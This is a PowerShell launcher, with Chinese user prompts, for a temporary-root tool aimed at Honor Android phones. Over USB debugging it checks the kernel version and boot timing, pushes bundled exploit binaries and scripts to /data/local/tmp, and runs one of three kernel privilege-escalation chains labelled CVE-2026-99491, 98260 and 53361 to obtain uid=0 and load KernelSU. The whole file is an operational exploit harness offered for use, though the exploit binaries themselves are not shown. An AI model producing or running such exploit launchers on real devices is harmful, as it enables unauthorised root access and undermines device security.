param(
    [string]$Serial = "",
    [ValidateSet("kernelsu", "ksunext", "sukisu", "nova")]
    [string]$Manager = "kernelsu",
    [ValidateSet("99491", "98260", "53361")]
    [string]$Chain = "99491"
)

$ErrorActionPreference = "Stop"
$HERE = Split-Path -Parent $MyInvocation.MyCommand.Path
$PAYLOAD = Join-Path $HERE "payload"
$WORK = "/data/local/tmp/cve99491"
$REL = "6.12.58-android16-6-g142ddad31e60-abogki576095858-4k"
$KERNELS_98260 = @(
    $REL,
    "6.12.58-android16-6-g3a7ac1674240-abogki541502914-4k",
    "6.12.38-android16-5-gfde7767f6ef6-abogki481467632-4k"
)

function Fail([string]$message) {
    Write-Host ""
    Write-Host "错误: $message" -ForegroundColor Red
    exit 1
}

if ($PSBoundParameters.Count -eq 0) {
    Write-Host ""
    Write-Host "荣耀临时 root 工具 · USB 调试电脑版"
    Write-Host "=============================================="
    Write-Host "  1. CVE-2026-99491  主链 · 已验证 · 6.12.58"
    Write-Host "  2. CVE-2026-98260  实验备用 · 6.12.58 / 6.12.38"
    Write-Host "  3. CVE-2026-53361  实验备用 · 6.12.58"
    Write-Host ""
    $choice = Read-Host "请选择漏洞链 [1/2/3，默认 1]"
    if ($null -eq $choice) { $choice = "" } else { $choice = $choice.Trim() }
    switch ($choice) {
        "1" { $Chain = "99491" }
        "2" { $Chain = "98260" }
        "3" { $Chain = "53361" }
        ""  { $Chain = "99491" }
        "99491" { $Chain = "99491" }
        "98260" { $Chain = "98260" }
        "53361" { $Chain = "53361" }
        default { Fail "无效选择: $choice" }
    }
    Write-Host "已选择 CVE-2026-$Chain；管理器使用 KernelSU 官方（可用 -Manager 切换）。"
    Write-Host ""
}

switch ($Manager) {
    "kernelsu" { $PKG = "me.weishu.kernelsu";  $FLAVOR = "kernelsu"; $LABEL = "KernelSU" }
    "ksunext"  { $PKG = "com.rifsxd.ksunext";  $FLAVOR = "next";     $LABEL = "KernelSU Next" }
    "sukisu"   { $PKG = "com.sukisu.ultra";    $FLAVOR = "sukisu";   $LABEL = "SukiSU Ultra" }
    "nova"     { $PKG = "com.sukisu.nova";     $FLAVOR = "nova";     $LABEL = "SukiSU Nova" }
    default    { Fail "不支持的管理器: $Manager" }
}

if ($Chain -ne "99491" -and $Manager -ne "kernelsu") {
    Fail "CVE-2026-$Chain 备用链仅支持 KernelSU 官方管理器（kernelsu）。"
}

switch ($Chain) {
    "99491" {
        $chainDir = $PAYLOAD
        $baseFiles = @("exp", "ksud", "kernelsu.ko", "profile.json", "extract_manager.sh")
    }
    "98260" {
        $chainDir = Join-Path $PAYLOAD "cve98260"
        $baseFiles = @("run.sh", "root_stage.sh", "magicroot", "libmagicroot.so", "clean.sh")
    }
    "53361" {
        $chainDir = Join-Path $PAYLOAD "cve53361"
        $baseFiles = @("cve53361", "ksu_chain.sh", "cve53361-post.sh", "hb-manager.ko",
            "ko_patch", "ksud-cleanroom", "syms_kernel.txt", "run_53361.sh")
    }
    default { Fail "不支持的漏洞链: $Chain" }
}

$adbCmdInfo = Get-Command adb -ErrorAction SilentlyContinue
if (-not $adbCmdInfo) {
    Fail "找不到 adb。请安装 Android platform-tools，并把 adb 加入 PATH。"
}
$adbCmd = $adbCmdInfo.Source
if (-not $adbCmd) { $adbCmd = "adb" }

foreach ($f in $baseFiles) {
    if (-not (Test-Path (Join-Path $chainDir $f))) {
        Fail "payload 缺少 $f。请完整解压本文件夹。"
    }
}

if (-not $Serial) {
    $allDevices = @()
    & $adbCmd devices | Select-Object -Skip 1 | ForEach-Object {
        if ($_ -match '^(\S+)\s+device\s*$') {
            $allDevices += $Matches[1]
        }
    }
    if ($allDevices.Count -eq 0) {
        Write-Host "未检测到已授权的 USB 调试设备。" -ForegroundColor Yellow
        & $adbCmd devices
        Fail "请开启 USB 调试、连接电脑并在手机上允许调试。"
    }
    $usbDevices = @($allDevices | Where-Object { $_ -notmatch ':' -and $_ -notmatch '_adb-tls-connect' })
    if ($usbDevices.Count -eq 1) {
        $Serial = $usbDevices[0]
    } elseif ($allDevices.Count -eq 1) {
        $Serial = $allDevices[0]
    } else {
        Write-Host "检测到多台设备:" -ForegroundColor Yellow
        $allDevices | ForEach-Object { Write-Host "  $_" }
        Fail "请连接唯一设备，或使用 -Serial 指定序列号，例如: usb_root.bat -Serial <序列号>"
    }
}

function Get-ShellOutput([string]$Command) {
    $out = & $adbCmd -s $Serial shell $Command 2>&1
    return ((($out -join "`n") -replace "`r", "").Trim())
}

function Get-ShellLine([string]$Command) {
    $out = Get-ShellOutput $Command
    if (-not $out) { return "" }
    return (($out -split "`n")[0]).Trim()
}

$state = (& $adbCmd -s $Serial get-state 2>&1 | Out-String).Trim()
if ($state -ne "device") {
    Fail "ADB 设备 $Serial 当前状态为 '$state'。请确认 USB 调试已开启并允许调试。"
}

$model = Get-ShellLine "getprop ro.product.model"
$kernel = Get-ShellLine "uname -r"
$kernelShort = ($kernel -split "-")[0]
Write-Host "ADB 设备: $Serial"
Write-Host "设备型号: $model"
Write-Host "内核版本: $kernelShort"
Write-Host "漏洞链: CVE-2026-$Chain"

if ($Chain -eq "99491" -or $Chain -eq "53361") {
    if ($kernel -ne $REL) {
        Fail "CVE-2026-$Chain 仅支持内核 6.12.58"
    }
} else {
    if ($KERNELS_98260 -notcontains $kernel) {
        Fail "CVE-2026-98260 仅支持内核 6.12.58 / 6.12.38"
    }
}

$syms = ""
if ($Chain -eq "99491") {
    $syms = "ko-syms-$REL.txt"
    if (-not (Test-Path (Join-Path $chainDir $syms))) {
        Fail "payload 缺少 6.12.58 符号表"
    }
} elseif ($Chain -eq "98260") {
    $syms = "ko-syms-$kernel.txt"
    if (-not (Test-Path (Join-Path $chainDir $syms))) {
        Fail "payload 缺少当前内核符号表: $syms"
    }
}

$mods = Get-ShellLine "grep '^kernelsu ' /proc/modules 2>/dev/null"
if ($mods) {
    Write-Host "检测到 KernelSU 内核模块已加载。"
    Write-Host "如果手机弹出 KernelSU 授权，请允许。"
    $su = Get-ShellOutput "su -c id 2>&1"
    Write-Host $su
    if ($su -match "uid=0") {
        Write-Host "当前已经是临时 root（本次开机有效），不需要重复执行。" -ForegroundColor Green
        exit 0
    }
    Fail "KernelSU 模块已加载但 su 不可用，请重启手机后再试。"
}

$bootId = Get-ShellLine "cat /proc/sys/kernel/random/boot_id 2>/dev/null"
$parked = Get-ShellLine "cat $WORK/PARKED 2>/dev/null"
if ($bootId -and ($bootId -eq $parked)) {
    Fail "当前开机周期存在 PARKED 标记。必须完整重启手机并等待至少 5 分钟后再试。"
}
if ($Chain -eq "98260") {
    $parked2 = Get-ShellLine "cat /data/local/tmp/cve98260/PARKED 2>/dev/null"
    if ($bootId -and ($bootId -eq $parked2)) {
        Fail "98260 在当前开机周期留下了 PARKED 标记。必须完整重启手机后再试。"
    }
}
$ran = Get-ShellLine "cat $WORK/exp.bootid 2>/dev/null"
if ($bootId -and ($bootId -eq $ran)) {
    Fail "本次开机已经运行过一次提权。请重启手机并等待至少 5 分钟后再试。"
}

if ($Chain -ne "99491") {
    $PKG = "me.weishu.kernelsu"
    $LABEL = "KernelSU"
    $FLAVOR = "kernelsu"
}

$pkgPath = Get-ShellLine "pm path $PKG 2>/dev/null"
if ($pkgPath -notmatch '^package:') {
    Fail "手机上未安装所选管理器 $LABEL ($PKG)。请先安装，或换用 -Manager kernelsu。"
}
Write-Host "管理器: $LABEL ($PKG)"

$upText = Get-ShellLine "cut -d. -f1 /proc/uptime 2>/dev/null"
$up = 0
if ([int]::TryParse($upText, [ref]$up)) {
    Write-Host "已开机: $up 秒"
    if ($up -lt 300) {
        $remain = 300 - $up
        Write-Host "开机不足 5 分钟，等待 $remain 秒后自动继续（Ctrl+C 可取消）..."
        while ($remain -gt 0) {
            Write-Host "`r等待中... $remain 秒" -NoNewline
            Start-Sleep -Seconds 1
            $remain--
        }
        Write-Host ""
    }
} else {
    Write-Host "[!] 未读取到开机时间，继续执行。"
}
if ($up -gt 900) {
    Fail "本次开机已经运行 $up 秒，超过 15 分钟。请重启手机，开机后等待至少 5 分钟并在 15 分钟内再试。"
}

$pushFiles = @($baseFiles)
if ($Chain -ne "53361") { $pushFiles += $syms }

Write-Host ""
Write-Host "部署 CVE-2026-$Chain payload ..."

if ($Chain -eq "99491") {
    $remove = "mkdir -p $WORK; rm -rf $WORK/cache; rm -f $WORK/exp $WORK/kernelsu.ko $WORK/ksud $WORK/profile.json $WORK/extract_manager.sh $WORK/$syms $WORK/ksu-patched.ko $WORK/ksu-patched2.ko"
    $removeOut = Get-ShellOutput $remove
    if ($removeOut -match "Permission denied") {
        Fail "部署前清理旧文件失败: $removeOut"
    }
    foreach ($f in $pushFiles) {
        Write-Host "  push $f"
        & $adbCmd -s $Serial push (Join-Path $chainDir $f) "$WORK/$f" | Out-Null
        if ($LASTEXITCODE -ne 0) { Fail "adb push 失败: $f" }
    }
    Get-ShellOutput "chmod 755 $WORK/exp $WORK/ksud" | Out-Null

    if ($Manager -eq "kernelsu") {
        $ksud = "$WORK/ksud"
        $ko = "$WORK/kernelsu.ko"
        Write-Host "使用内置 KernelSU 官方 ksud/LKM。"
    } else {
        Write-Host "从管理器安装包中提取 ksud/LKM..."
        $ex = Get-ShellOutput "sh $WORK/extract_manager.sh $PKG $WORK 2>&1"
        Write-Host $ex
        if ($ex -notmatch "MGR_OK") {
            Fail "管理器载荷提取失败。请确认管理器已安装，或改用 -Manager kernelsu。"
        }
        $ksud = "$WORK/cache/ksud"
        $ko = "$WORK/cache/kernelsu.ko"
    }
    $cmd = "cd $WORK && CVE99491_KSUD=$ksud CVE99491_KO=$ko CVE99491_KSU_MANAGER=$PKG CVE99491_FLAVOR=$FLAVOR ./exp --mode=real_cred --ksu --profile ./profile.json --workdir $WORK --pm-backend=pm --syms ./$syms 2>&1"
} elseif ($Chain -eq "98260") {
    $target = "/data/local/tmp/cve98260"
    $removeOut = Get-ShellOutput "mkdir -p $target; rm -rf $target/cache; rm -f $target/*"
    foreach ($f in $pushFiles) {
        Write-Host "  push $f"
        & $adbCmd -s $Serial push (Join-Path $chainDir $f) "$target/$f" | Out-Null
        if ($LASTEXITCODE -ne 0) { Fail "adb push 失败: $f" }
    }
    Get-ShellOutput "chmod 755 $target/magicroot $target/libmagicroot.so $target/run.sh $target/root_stage.sh" | Out-Null
    $markOut = Get-ShellOutput "mkdir -p $WORK && printf '%s\n' '$bootId' > $WORK/exp.bootid 2>&1"
    if ($markOut -match "Permission denied") { Fail "写入本次开机标记失败: $markOut" }
    $cmd = "cd $target && sh run.sh 2>&1"
} else {
    $target = "/data/local/tmp/pc53361"
    $removeOut = Get-ShellOutput "mkdir -p $target; rm -f $target/*"
    foreach ($f in $pushFiles) {
        Write-Host "  push $f"
        & $adbCmd -s $Serial push (Join-Path $chainDir $f) "$target/$f" | Out-Null
        if ($LASTEXITCODE -ne 0) { Fail "adb push 失败: $f" }
    }
    Get-ShellOutput "chmod 755 $target/cve53361 $target/ksu_chain.sh $target/cve53361-post.sh $target/ksud-cleanroom $target/ko_patch $target/run_53361.sh" | Out-Null
    $markOut = Get-ShellOutput "mkdir -p $WORK && printf '%s\n' '$bootId' > $WORK/exp.bootid 2>&1"
    if ($markOut -match "Permission denied") { Fail "写入本次开机标记失败: $markOut" }
    $cmd = "CVE53361_SRC=$target CVE53361_MANAGER_PKG=me.weishu.kernelsu sh $target/run_53361.sh 2>&1"
}

Write-Host ""
Write-Host "开始执行 CVE-2026-$Chain 提权，通常需要 1-3 分钟。"
Write-Host "请保持手机亮屏，不要触摸屏幕、不要切换应用。"
& $adbCmd -s $Serial shell $cmd 2>&1 | ForEach-Object { Write-Host $_ }

Write-Host ""
Write-Host "检查 root 是否生效..."
Write-Host "如果手机弹出 KernelSU 授权，请允许。"
$su = Get-ShellOutput "su -c id 2>&1"
Write-Host $su
if ($su -match "uid=0") {
    Write-Host "临时 ROOT 成功（仅本次开机有效，重启后失效）。" -ForegroundColor Green
    Write-Host "漏洞链: CVE-2026-$Chain"
    Write-Host "请打开 KernelSU 管理器，确认状态显示“工作中”。"
    exit 0
}

Write-Host "临时 ROOT 失败。请重启手机并等待至少 5 分钟后再试；不要在同一开机周期重复运行。" -ForegroundColor Red
exit 1
